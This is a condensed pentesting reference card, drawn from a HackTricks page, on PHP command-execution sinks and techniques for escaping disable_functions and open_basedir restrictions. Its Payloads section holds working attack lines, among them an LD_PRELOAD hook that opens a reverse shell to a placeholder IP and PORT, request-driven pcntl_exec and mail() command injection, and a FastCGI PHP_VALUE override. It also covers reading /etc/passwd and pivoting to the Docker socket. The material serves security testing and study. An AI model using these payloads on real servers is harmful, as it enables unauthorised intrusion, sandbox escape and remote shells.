# PHP Command/Code Exec & disable_functions / open_basedir Bypass

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/README.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/README.md)

> Catalogue of PHP command/code-execution sinks plus techniques to escape disable_functions and open_basedir restrictions once arbitrary PHP execution is achieved, turning a limited webshell into full OS command execution and filesystem access.

## Fire when you see (fingerprints)
- PHP backend (phpinfo() output, X-Powered-By: PHP, .php endpoints, PHPSESSID cookie)
- phpinfo() reveals disable_functions and open_basedir directive values
- Attacker already has arbitrary PHP exec (webshell, LFI+log poisoning, deserialization, eval sink)
- php-fpm present: Unix socket under /var/run or /run (php-fpm.sock)
- Loadable extensions: pcntl (pcntl.so), mbstring, imap, libvirt, gnupg, imagick, FFI (ffi.enable)
- allow_url_fopen=On / allow_url_include=On in config


## Detection
- Enumerate which exec functions are NOT in disable_functions (exec, system, passthru, shell_exec, popen, proc_open, pcntl_exec, backticks) — one surviving function = full command exec
- Use p0wny-shell to auto-identify available command-exec functions
- Automated: dfunc-bypasser (teambi0s) names a usable bypass function; l3m0n/Bypass_Disable_functions_Shell tries several methods
- Confirm open_basedir with @file_get_contents('/etc/passwd') before/after a bypass attempt; check ini_set() return value rather than assuming directive changed
- Locate php-fpm socket via glob:// directory listing of /v??/run/*


## Exploitation
- Direct command exec functions: exec, passthru, system, shell_exec, backticks, popen, proc_open, pcntl_exec, mail/mb_send_mail (-H 'exec ...' sendmail option), dl()
- Code-exec sinks: eval, assert (pre-8.0), preg_replace /e (pre-7.0), create_function (pre-8.0), include/require (LFI/RFI), ${...} interpolation, dynamic $_GET['f']($_GET['a']), ReflectionFunction->invoke
- pcntl_exec('/bin/bash',['-c',$cmd]) runs when pcntl loaded even if system()/exec() are blocked; replaces current process, args must be an array, output goes straight to response stream
- LD_PRELOAD bypass: PHP launches external binary (mail/mb_send_mail/imap_mail/libvirt_connect/gnupg_init/new imagick()) with attacker-set LD_PRELOAD pointing to malicious .so whose getuid() runs a shell
- Chankro automates LD_PRELOAD+mail() chain (needs mail & putenv NOT disabled): python2 chankro.py --arch 64 --input shell.sh --path /tmp --output bicho.php
- FFI (ffi.enable=true) calls native library functions directly, defeating any function-name blocklist


## Escalation
- Full open_basedir bypass via PHP-FPM FastCGI: speak FastCGI to php-fpm.sock, send PHP_VALUE overriding open_basedir=/ and auto_prepend_file=php://input to run arbitrary PHP outside the jail (FCGIClient class PoC)
- Command exec -> read SSH keys / dump DB / enumerate box -> privilege escalation
- Socket pivot: stream_socket_client to unix:///var/run/docker.sock (Docker Engine API) or php-fpm socket — open_basedir does not restrict Unix sockets


## Bypasses
- open_basedir relative-path bug (PHP <=8.2): chdir into writable allowed dir, ini_set('open_basedir', $base.PATH_SEPARATOR.'./../../../'), chdir back — appended relative entry now resolves above tree; rejected in 8.3 (blocks '..')
- glob:// wildcard listing to escape open_basedir for directory enumeration: new DirectoryIterator('glob:///v??/run/*') or /e??/* for /etc (lists dirs only, cannot read files)
- PHP_VALUE via FastCGI overrides open_basedir but NOT disable_functions (the latter only settable in .ini)
- Unix-domain sockets not covered by open_basedir (stream_socket_client)
- mm0r1/php-filter-bypass exploit collection claims PHP 5.x-8.0 (verify exact build); plus module/version-specific: mod_cgi, dl(), Perl extension safe_mode, mem, imagick 3.3.0, shellshock, ioncube, curl 5.2.4/5.2.5, win32std


## Payloads
```
echo system("uname -a");
pcntl_exec('/bin/bash',['-c',$_REQUEST['cmd']]);
mail('','','','','-H "exec /www/readflag.sh"');
$_GET['func_name']($_GET['argument']);
<?php preg_replace('/.*/e','system("whoami");',''); ?>
$php_value="allow_url_include = On\nopen_basedir = /\nauto_prepend_file = php://input"; (FastCGI PHP_VALUE)
uid_t getuid(void){unsetenv("LD_PRELOAD");system("bash -c 'sh -i >& /dev/tcp/IP/PORT 0>&1'");return 1;} (LD_PRELOAD .so)
stream_socket_client('unix:///var/run/docker.sock',...)
```


## Tools
- p0wny-shell
- dfunc-bypasser (teambi0s)
- Chankro (TarlogicSecurity)
- phpwebshelllimited (carlospolop)
- l3m0n/Bypass_Disable_functions_Shell
- mm0r1/exploits php-filter-bypass
- fuzzphunc lazyFuzzer.py


## Notes
- disable_functions blocks named internal functions; open_basedir restricts path-based FS ops only — neither is a full OS sandbox
- disable_functions can ONLY be set in php.ini/conf.d, not overridden at runtime or via FastCGI PHP_VALUE
- Callback-accepting functions (array_map, usort, preg_replace_callback, call_user_func, register_shutdown_function, etc.) let an attacker invoke an arbitrary function by name
- Filesystem functions become sinks when attacker controls a path/URL arg (e.g. copy($_GET['s'],$_GET['d']) with allow_url_fopen = SSRF/remote fetch+write)
- Exposed phpinfo() is a high-value info leak (config, paths, extensions, env)


## Diagrams to review (not in text)
- `../../../../images/image (545).png` — Screenshot of full open_basedir bypass via FastCGI/php-fpm — look for the FastCGI request params/PHP_VALUE values that override open_basedir
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (545).png
- `../../../../images/image (577).png` — Second screenshot of the FastCGI open_basedir bypass in action (response showing /etc/passwd read); mechanism covered in code but exact output only in image
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (577).png


## Related
- disable_functions-bypass-php-fpm-fastcgi.md
- disable_functions-bypass-dl-function.md
- disable_functions-bypass-via-mem.md
- disable_functions-bypass-mod_cgi.md
- disable_functions-bypass-php-7.0-7.4-nix-only.md
- legacy-php-safe-mode-bypasses.md
- runtime-api-and-daemon-exposure.md (Docker socket)
